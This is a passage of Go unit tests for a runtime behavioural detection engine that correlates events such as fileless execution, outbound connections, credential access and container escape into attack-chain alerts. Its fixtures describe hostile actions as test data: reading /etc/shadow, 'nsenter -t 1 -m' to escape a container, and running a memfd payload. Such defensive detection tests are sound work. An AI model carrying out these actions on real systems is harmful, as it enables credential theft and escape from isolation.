			evt.DestPort = 8080
			want = "python3"
		}
		if got := exploitToolName(&evt); got != want {
			t.Errorf("exploit tool for %s = %q, want %q", ip, got, want)
		}
	}
}

func TestBehavioralCorrelationScopes(t *testing.T) {
	const qemu, server = "qemu-guest-agent.service", "vulnfrog-server.service"
	now := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	for _, tc := range []struct {
		name  string
		a, b  models.RuntimeEvent
		basis string
	}{
		{"independent root services", models.RuntimeEvent{PID: 10, CgroupUnit: qemu}, models.RuntimeEvent{PID: 20, CgroupUnit: server}, ""},
		{"independent users", models.RuntimeEvent{PID: 10, CgroupUnit: qemu}, models.RuntimeEvent{PID: 20, UID: 1000, Comm: "apex_log.py"}, ""},
		{"root service vs unscoped root", models.RuntimeEvent{PID: 10, PPID: 1, CgroupUnit: qemu}, models.RuntimeEvent{PID: 20, PPID: 1}, ""},
		{"container root vs host root", models.RuntimeEvent{PID: 10, PPID: 1, ContainerID: "abc"}, models.RuntimeEvent{PID: 20, PPID: 1}, ""},
		{"daemonized root chain without cgroups", models.RuntimeEvent{PID: 10, PPID: 1}, models.RuntimeEvent{PID: 20, PPID: 1}, "same_root_context"},
		{"different containers", models.RuntimeEvent{PID: 10, UID: 42, ContainerID: "a"}, models.RuntimeEvent{PID: 20, UID: 42, ContainerID: "b"}, ""},
		{"different units same user", models.RuntimeEvent{PID: 10, UID: 42, CgroupUnit: qemu}, models.RuntimeEvent{PID: 20, UID: 42, CgroupUnit: server}, ""},
		{"dns across units", models.RuntimeEvent{PID: 10, CgroupUnit: qemu}, models.RuntimeEvent{PID: 20, CgroupUnit: server, RuleID: RuleSuspiciousDNS}, ""},
		{"dns missing metadata", models.RuntimeEvent{PID: 10, CgroupUnit: qemu}, models.RuntimeEvent{RuleID: RuleSuspiciousDNS}, ""},
		{"dns missing reverse", models.RuntimeEvent{RuleID: RuleSuspiciousDNS}, models.RuntimeEvent{RuleID: RuleMemfdExec, PID: 10}, ""},
		{"same pid", models.RuntimeEvent{PID: 10}, models.RuntimeEvent{PID: 10}, "same_pid"},
		{"parent child", models.RuntimeEvent{PID: 10}, models.RuntimeEvent{PID: 20, PPID: 10}, "parent_child"},
		{"shared ancestor", models.RuntimeEvent{PID: 10, PPID: 5}, models.RuntimeEvent{PID: 20, PPID: 5}, "shared_ancestor"},
		{"same container", models.RuntimeEvent{PID: 10, ContainerID: "abc"}, models.RuntimeEvent{PID: 20, ContainerID: "abc"}, "same_container"},
		{"same unit", models.RuntimeEvent{PID: 10, CgroupUnit: qemu}, models.RuntimeEvent{PID: 20, CgroupUnit: qemu}, "same_cgroup_unit"},
		{"same user", models.RuntimeEvent{PID: 10, UID: 42}, models.RuntimeEvent{PID: 20, UID: 42}, "same_uid"},
		{"privilege transition", models.RuntimeEvent{PID: 10, CgroupUnit: qemu, UID: 42}, models.RuntimeEvent{PID: 20, CgroupUnit: server, RuleID: RuleUnexpectedPrivEsc}, "escalation_bridge:priv_esc"},
		{"privilege same lineage", models.RuntimeEvent{PID: 10}, models.RuntimeEvent{PID: 20, PPID: 10, RuleID: RuleUnexpectedPrivEsc}, "escalation_bridge:priv_esc"},
		{"escape to host", models.RuntimeEvent{PID: 10, ContainerID: "abc", RuleID: RuleContainerEscape}, models.RuntimeEvent{PID: 20}, "escalation_bridge:container_escape"},
		{"legacy", models.RuntimeEvent{}, models.RuntimeEvent{}, "host_window_fallback"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			engine := NewBehavioralEngine()
			if tc.a.RuleID == "" {
				tc.a.RuleID = RuleMemfdExec
			}
			if tc.b.RuleID == "" {
				tc.b.RuleID = RuleSuspiciousOutbound
			}
			engine.ObserveRuntime("h", tc.a, nil, nil, now)
			alerts := engine.ObserveRuntime("h", tc.b, nil, nil, now.Add(time.Second))
			chain, ok := alertByRule(alerts, RuleAgenticAttackChain)
			if ok != (tc.basis != "") {
				t.Fatalf("chain=%v, want basis %q, evidence=%v", ok, tc.basis, chain.Evidence)
			}
			if ok && !slices.Equal(chain.Evidence["correlation_basis"].([]string), []string{tc.basis}) {
				t.Fatalf("correlation basis = %v, want %s", chain.Evidence["correlation_basis"], tc.basis)
			}
		})
	}
}

func TestBehavioralLinkedComponentEvidence(t *testing.T) {
	engine := NewBehavioralEngine()
	now := time.Now()
	add := func(evt models.RuntimeEvent) (BehavioralAlert, bool) {
		now = now.Add(time.Second)
		return alertByRule(engine.ObserveRuntime("h", evt, nil, nil, now), RuleAgenticAttackChain)
	}
	add(models.RuntimeEvent{PID: 10, PPID: 1, CgroupUnit: "one.service", RuleID: RuleMemfdExec, Comm: "first"})
	add(models.RuntimeEvent{PID: 30, PPID: 1, CgroupUnit: "other.service", RuleID: RuleMemfdExec, Comm: "unrelated"})
	if chain, ok := add(models.RuntimeEvent{PID: 40, PPID: 1, CgroupUnit: "third.service", RuleID: RuleCredentialAccess}); ok {
		t.Fatalf("unrelated workloads linked: %v", chain.Evidence)
	}
	child := models.RuntimeEvent{PID: 20, PPID: 10, CgroupUnit: "two.service", RuleID: RulePreloadPersistence}
	if _, ok := add(child); !ok {
		t.Fatal("parent-child correlation missing")
	}
	last := models.RuntimeEvent{PID: 21, PPID: 1, CgroupUnit: "two.service", RuleID: RuleSuspiciousOutbound}
	chain, ok := add(last)
	if !ok {
		t.Fatal("transitive chain did not fire for new stage")
	}
	evidence := chain.Evidence
	if !slices.Equal(evidence["stages"].([]string), []string{StageFilelessExec, StageOutboundC2, StagePersistence}) ||
		!slices.Equal(evidence["correlation_basis"].([]string), []string{"parent_child", "same_cgroup_unit"}) ||
		evidence["stage_count"] != 3 || evidence["stage_details"].(map[string]string)[StageFilelessExec] != "first" {
		t.Fatalf("incorrect component evidence: %v", evidence)
	}
	contributors := evidence["stage_contributors"].(map[string]any)
	fileless := contributors[StageFilelessExec].(map[string]any)
	if len(contributors) != 3 || fileless["pid"] != uint32(10) || fileless["ppid"] != uint32(1) || fileless["uid"] != uint32(0) ||
		fileless["cgroup_unit"] != "one.service" || fileless["rule_id"] != RuleMemfdExec {
		t.Fatalf("incorrect contributor metadata: %v", contributors)
	}
	if _, ok := add(last); ok {
		t.Fatal("repeated linked stage bypassed cooldown")
	}
	if _, ok := add(models.RuntimeEvent{PID: 30, CgroupUnit: "other.service", RuleID: RulePreloadPersistence}); !ok {
		t.Fatal("independent new chain lost to cooldown")
	}
	authEngine := NewBehavioralEngine()
	authEngine.ObserveAuthBurst("h", "host", "10.0.0.1", 10, now)
	chain, ok = alertByRule(authEngine.ObserveRuntime("h", child, nil, nil, now), RuleAgenticAttackChain)
	if !ok || !slices.Contains(chain.Evidence["correlation_basis"].([]string), "escalation_bridge:auth_burst") {
		t.Fatalf("missing auth bridge: %v", chain.Evidence)
	}
}

func TestBehavioralLineageLifecycle(t *testing.T) {
	now := time.Now()
	engine := NewBehavioralEngine()
	engine.ObserveRuntime("h", models.RuntimeEvent{PID: 10, PPID: 5}, nil, nil, now)
	tx := engine.BeginRuntimeBatch("ws", "h", now)
	tx.ObserveRuntime(models.RuntimeEvent{PID: 11, PPID: 10, RuleID: RuleMemfdExec}, nil, nil, now)
	engine.ObserveRuntime("h", models.RuntimeEvent{PID: 20, PPID: 5}, nil, nil, now)
	if _, ok := tx.draft.lineage[20]; ok {
		t.Fatal("draft and live lineage shared a map")
	}
	tx.CommitAfterLogAppend(nil)
	alerts := engine.ObserveRuntime("h", models.RuntimeEvent{PID: 21, PPID: 20, RuleID: RuleSuspiciousOutbound}, nil, nil, now)
	chain, ok := alertByRule(alerts, RuleAgenticAttackChain)
	if !ok || !slices.Contains(chain.Evidence["correlation_basis"].([]string), "shared_ancestor") {
		t.Fatalf("missing multi-hop ancestry after commit: %v", chain.Evidence)
	}
	h := engine.hosts["h"]
	for pid := uint32(100); pid < 100+maxLineageEntries; pid++ {
		h.recordLineage(pid, pidLineageEntry{at: now.Add(time.Second), obsID: uint64(pid)})
	}
	if len(h.lineage) != maxLineageEntries || h.lineage[10].ppid != 0 {
		t.Fatalf("lineage size = %d, old entry = %+v", len(h.lineage), h.lineage[10])
	}
	h.prune(now.Add(killChainWindow + 2*time.Second))
	if len(h.lineage) != 0 {
		t.Fatalf("expired lineage retained %d PIDs", len(h.lineage))
	}
}

func TestBehavioralContextAppliesBeforeCorrelation(t *testing.T) {
	now := time.Now()
	engine := NewBehavioralEngine()
	dns := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "worker", DestIP: "8.8.8.8", DestPort: 53, RuleID: RuleSuspiciousDNS}
	ctx := EvalContext{HostDNSResolvers: []string{dns.DestIP}, RuntimeExceptions: []models.RuntimeException{
		{RuleID: RuleCredentialAccess, ExeGlob: "/usr/bin/job", HostIDs: []string{"h"}, Reason: "maintenance"},
	}}
	if got := classifySensorEventWithContext(&dns, 0, nil, ctx); got != sensorActionDrop {
		t.Fatalf("configured resolver classified as %d", got)
	}
	engine.ObserveRuntimeWithContext("h", dns, nil, nil, now, ctx)
	tx := engine.BeginRuntimeBatch("ws", "h", now)
	tx.ObserveRuntimeWithContext(models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, Exe: "/usr/bin/job", FilePath: "/etc/shadow", RuleID: RuleCredentialAccess}, nil, nil, now, ctx)
	if len(tx.draft.stages) != 0 {
		t.Fatalf("suppressed events contributed stages: %+v", tx.draft.stages)
	}
	tx.Rollback()
}

func TestBehavioralContainerEscapeDoesNotBridgeUnrelatedHostServices(t *testing.T) {
	base := time.Date(2026, 5, 1, 12, 0, 0, 0, time.UTC)
	for _, cid := range []string{"", "host"} {
		engine := NewBehavioralEngine()
		escape := models.RuntimeEvent{
			Kind: models.RuntimeKindExec, HostID: "h1", Timestamp: base,
			PID: 100, PPID: 1, UID: 0, ContainerID: cid, CgroupUnit: "svc-a.service",
			Comm: "nsenter", Exe: "/usr/bin/nsenter", Args: "nsenter -t 1 -m",
		}
		fileless := models.RuntimeEvent{
			Kind: models.RuntimeKindExec, HostID: "h1", Timestamp: base.Add(5 * time.Second),
			PID: 200, PPID: 1, UID: 1000, ContainerID: cid, CgroupUnit: "svc-b.service",
			Comm: "worker", Exe: "/memfd:payload (deleted)",
		}
		engine.ObserveRuntime("h1", escape, nil, nil, base)
		alerts := engine.ObserveRuntime("h1", fileless, nil, nil, fileless.Timestamp)
		if chain, ok := alertByRule(alerts, RuleAgenticAttackChain); ok {
			t.Fatalf("unrelated host services (container=%q) falsely chained: %+v", cid, chain.Evidence)
		}
	}
}
